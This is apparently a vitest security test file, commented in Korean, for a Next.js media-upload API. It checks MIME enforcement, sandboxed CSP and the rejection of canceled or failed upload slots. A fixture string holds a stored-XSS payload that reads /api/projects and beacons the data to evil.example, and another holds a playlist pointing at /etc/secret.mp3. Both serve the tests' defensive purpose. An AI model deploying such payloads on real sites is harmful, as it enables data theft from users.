import fs from "node:fs";
import { describe, expect, it, vi } from "vitest";

// 라우트의 apiRoute() 는 요청 범위에서만 동작하는 connection() 을 부른다 — 단위 테스트에서는 바로 통과시킨다
vi.mock("next/server", () => ({ connection: async () => undefined }));

import { GET as fileRoute } from "@/app/api/media/[mediaId]/file/route";
import { PUT as uploadRoute } from "@/app/api/media/[mediaId]/upload/route";
import { POST as abortRoute } from "@/app/api/media/[mediaId]/abort/route";
import { PATCH as patchMediaRoute } from "@/app/api/media/[mediaId]/route";
import { POST as createSlotRoute } from "@/app/api/projects/[projectId]/media/route";
import { getSqlite } from "@/lib/db/client";
import { ACTIVE_UPLOAD_WINDOW_MS, failStalePendingUploads, getMedia, PENDING_UPLOAD_TIMEOUT_MS } from "@/lib/media/repo";
import { createProject } from "@/lib/projects/repo";
import { SERVED_FILE_CSP } from "@/lib/server/serve-file";
import { resolveDataPath } from "@/lib/server/storage";
import type { MediaDTO } from "@/lib/types";

/**
 * SEC-2 — 저장된 원본을 돌려줄 때 클라이언트가 보낸 MIME 을 쓰지 않는다(저장형 XSS).
 * SEC-1·upload-queued-cancel-ignored — 실패·취소된 슬롯에는 바이트를 받지 않는다.
 * correctness-4 — 브라우저 대기열의 슬롯이 30분 제한으로 잘못 실패 처리되지 않는다.
 */

const base = "http://127.0.0.1";
const p = <T extends Record<string, string>>(params: T) => ({ params: Promise.resolve(params) });
const HTML = "<!doctype html><script>fetch('/api/projects').then(r=>r.text()).then(t=>navigator.sendBeacon('https://evil.example/x',t))</script>";

async function createSlot(projectId: string, file: { name: string; size: number; type: string }) {
  const res = await createSlotRoute(
    new Request(`${base}/api/projects/${projectId}/media`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(file) }),
    p({ projectId }),
  );
  expect(res.status).toBe(201);
  return (await res.json()) as { media: MediaDTO; uploadUrl: string | null };
}

function putBytes(mediaId: string, body: string) {
  return uploadRoute(new Request(`${base}/api/media/${mediaId}/upload`, { method: "PUT", headers: { "Content-Type": "application/octet-stream" }, body }), p({ mediaId }));
}

describe("SEC-2 원본 파일 응답", () => {
  it("text/html 로 신고한 업로드도 확장자(mp4)로 정한 MIME 만 저장·응답하고, CSP sandbox·첨부로 내려 준다", async () => {
    const project = createProject({ title: "XSS 확인" });
    const { media } = await createSlot(project.id, { name: "x.mp4", size: Buffer.byteLength(HTML), type: "text/html" });
    expect(media.kind).toBe("video");
    expect(media.mimeType).toBe("video/mp4");
    expect((await putBytes(media.id, HTML)).status).toBe(200);
    // 서버에 저장된 행에도 클라이언트 MIME 이 남지 않는다
    expect(getMedia(media.id)!.mimeType).toBe("video/mp4");

    const res = await fileRoute(new Request(`${base}/api/media/${media.id}/file`), p({ mediaId: media.id }));
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("video/mp4");
    expect(res.headers.get("content-type")).not.toContain("html");
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    const csp = res.headers.get("content-security-policy") ?? "";
    expect(csp).toBe(SERVED_FILE_CSP);
    expect(csp).toMatch(/(^|;\s*)sandbox\b/);
    expect(csp).not.toContain("allow-scripts");
    expect(csp).toContain("default-src 'none'");
    // 분석이 끝나지 않은(ready 가 아닌) 파일은 inline 으로 주지 않는다
    expect(res.headers.get("content-disposition")).toMatch(/^attachment;/);
    await res.body?.cancel();
  });

  it("분석이 끝난 파일만 inline, 내려받는 이름은 저장된 확장자로 끝난다", async () => {
    const project = createProject({ title: "inline 확인" });
    const { media } = await createSlot(project.id, { name: "녹음.m4a", size: 4, type: "" });
    expect(media.mimeType).toBe("audio/mp4");
    expect((await putBytes(media.id, "abcd")).status).toBe(200);
    getSqlite().prepare(`UPDATE media_files SET status = 'ready', original_name = '녹음.html' WHERE id = ?`).run(media.id);
    const inline = await fileRoute(new Request(`${base}/api/media/${media.id}/file`), p({ mediaId: media.id }));
    expect(inline.headers.get("content-type")).toBe("audio/mp4");
    expect(inline.headers.get("content-disposition")).toMatch(/^inline;/);
    expect(decodeURIComponent(inline.headers.get("content-disposition")!.split("UTF-8''")[1]!)).toBe("녹음.html.m4a");
    await inline.body?.cancel();
    const dl = await fileRoute(new Request(`${base}/api/media/${media.id}/file?download=1`), p({ mediaId: media.id }));
    expect(dl.headers.get("content-disposition")).toMatch(/^attachment;/);
    await dl.body?.cancel();
  });
});

describe("SEC-1·업로드 취소 — 실패·취소된 슬롯은 바이트를 받지 않는다", () => {
  it("검증에 실패한 슬롯(.m3u8 + audio/mpeg)은 uploadUrl 이 없고, 직접 PUT 해도 409 — 원본을 저장하지 않는다", async () => {
    const project = createProject({ title: "우회 확인" });
    const created = await createSlot(project.id, { name: "pwn.m3u8", size: 151, type: "audio/mpeg" });
    expect(created.uploadUrl).toBeNull();
    expect(created.media.status).toBe("failed");
    expect(created.media.error?.code).toBe("UNSUPPORTED_TYPE");
    expect(created.media.kind).toBe("unknown");
    const res = await putBytes(created.media.id, "#EXTM3U\n#EXTINF:3.4,\n/etc/secret.mp3\n#EXT-X-ENDLIST\n");
    expect(res.status).toBe(409);
    const m = getMedia(created.media.id)!;
    expect(m.storagePath).toBeNull();
    expect(m.status).toBe("failed");
    expect(fs.existsSync(resolveDataPath(`media/${project.id}/${m.id}`))).toBe(false);
  });

  it("대기열에서 취소한 슬롯(UPLOAD_CANCELED)에 뒤늦게 PUT 하면 409, 실패 사유가 그대로 남는다", async () => {
    const project = createProject({ title: "취소 확인" });
    const { media } = await createSlot(project.id, { name: "tone-3s.wav", size: 4, type: "audio/wav" });
    const aborted = await abortRoute(
      new Request(`${base}/api/media/${media.id}/abort`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ reason: "canceled" }) }),
      p({ mediaId: media.id }),
    );
    expect(((await aborted.json()) as { media: MediaDTO }).media.error?.code).toBe("UPLOAD_CANCELED");
    const res = await putBytes(media.id, "RIFF");
    expect(res.status).toBe(409);
    expect(((await res.json()) as { error: { code: string; message: string } }).error).toMatchObject({ code: "UPLOAD_CANCELED" });
    const m = getMedia(media.id)!;
    expect([m.status, m.errorCode, m.storagePath]).toEqual(["failed", "UPLOAD_CANCELED", null]);
  });
});

describe("correctness-4 대기 중인 업로드 슬롯", () => {
  const ago = (id: string, ms: number) => getSqlite().prepare(`UPDATE media_files SET updated_at = ? WHERE id = ?`).run(Date.now() - ms, id);
  const setStatus = (id: string, status: string) => getSqlite().prepare(`UPDATE media_files SET status = ? WHERE id = ?`).run(status, id);

  it("같은 프로젝트에 최근 바이트를 받은 업로드가 있으면 30분 지난 대기 슬롯도 실패로 바꾸지 않는다", async () => {
    const project = createProject({ title: "대기열 확인" });
    const big = (await createSlot(project.id, { name: "big.mp4", size: 1000, type: "video/mp4" })).media;
    const queued = (await createSlot(project.id, { name: "queued.mp4", size: 1000, type: "video/mp4" })).media;
    setStatus(big.id, "uploading");
    ago(big.id, 10_000);
    ago(queued.id, PENDING_UPLOAD_TIMEOUT_MS + 60_000);
    failStalePendingUploads();
    expect(getMedia(queued.id)!.status).toBe("pending");

    // 앞선 업로드도 멈췄다면(최근 바이트 없음) 대기 슬롯은 실패 + 사유
    ago(big.id, ACTIVE_UPLOAD_WINDOW_MS + 60_000);
    failStalePendingUploads();
    const m = getMedia(queued.id)!;
    expect([m.status, m.errorCode]).toEqual(["failed", "UPLOAD_NOT_STARTED"]);
  });

  it("다른 프로젝트의 업로드는 이 프로젝트의 오래된 대기 슬롯을 살리지 않는다", async () => {
    const a = createProject({ title: "A" });
    const b = createProject({ title: "B" });
    const active = (await createSlot(a.id, { name: "a.mp3", size: 10, type: "" })).media;
    const stale = (await createSlot(b.id, { name: "b.mp3", size: 10, type: "" })).media;
    setStatus(active.id, "uploading");
    ago(stale.id, PENDING_UPLOAD_TIMEOUT_MS + 1000);
    failStalePendingUploads();
    expect(getMedia(stale.id)!.errorCode).toBe("UPLOAD_NOT_STARTED");
  });

  it("열린 탭의 keepAlive(PATCH)는 대기 슬롯의 갱신 시각만 늘리고, 다른 상태는 건드리지 않는다", async () => {
    const project = createProject({ title: "keepAlive" });
    const queued = (await createSlot(project.id, { name: "q.wav", size: 10, type: "" })).media;
    ago(queued.id, PENDING_UPLOAD_TIMEOUT_MS - 60_000);
    const res = await patchMediaRoute(
      new Request(`${base}/api/media/${queued.id}`, { method: "PATCH", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ keepAlive: true }) }),
      p({ mediaId: queued.id }),
    );
    expect(res.status).toBe(200);
    expect(Date.now() - getMedia(queued.id)!.updatedAt).toBeLessThan(5_000);
    // 그 뒤 30분 제한 검사에서도 살아 있다
    failStalePendingUploads(Date.now() + PENDING_UPLOAD_TIMEOUT_MS - 120_000);
    expect(getMedia(queued.id)!.status).toBe("pending");

    // 실패한 슬롯은 keepAlive 로 되살아나지 않는다
    setStatus(queued.id, "failed");
    ago(queued.id, 3_600_000);
    await patchMediaRoute(
      new Request(`${base}/api/media/${queued.id}`, { method: "PATCH", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ keepAlive: true }) }),
      p({ mediaId: queued.id }),
    );
    expect(Date.now() - getMedia(queued.id)!.updatedAt).toBeGreaterThan(3_000_000);
  });
});
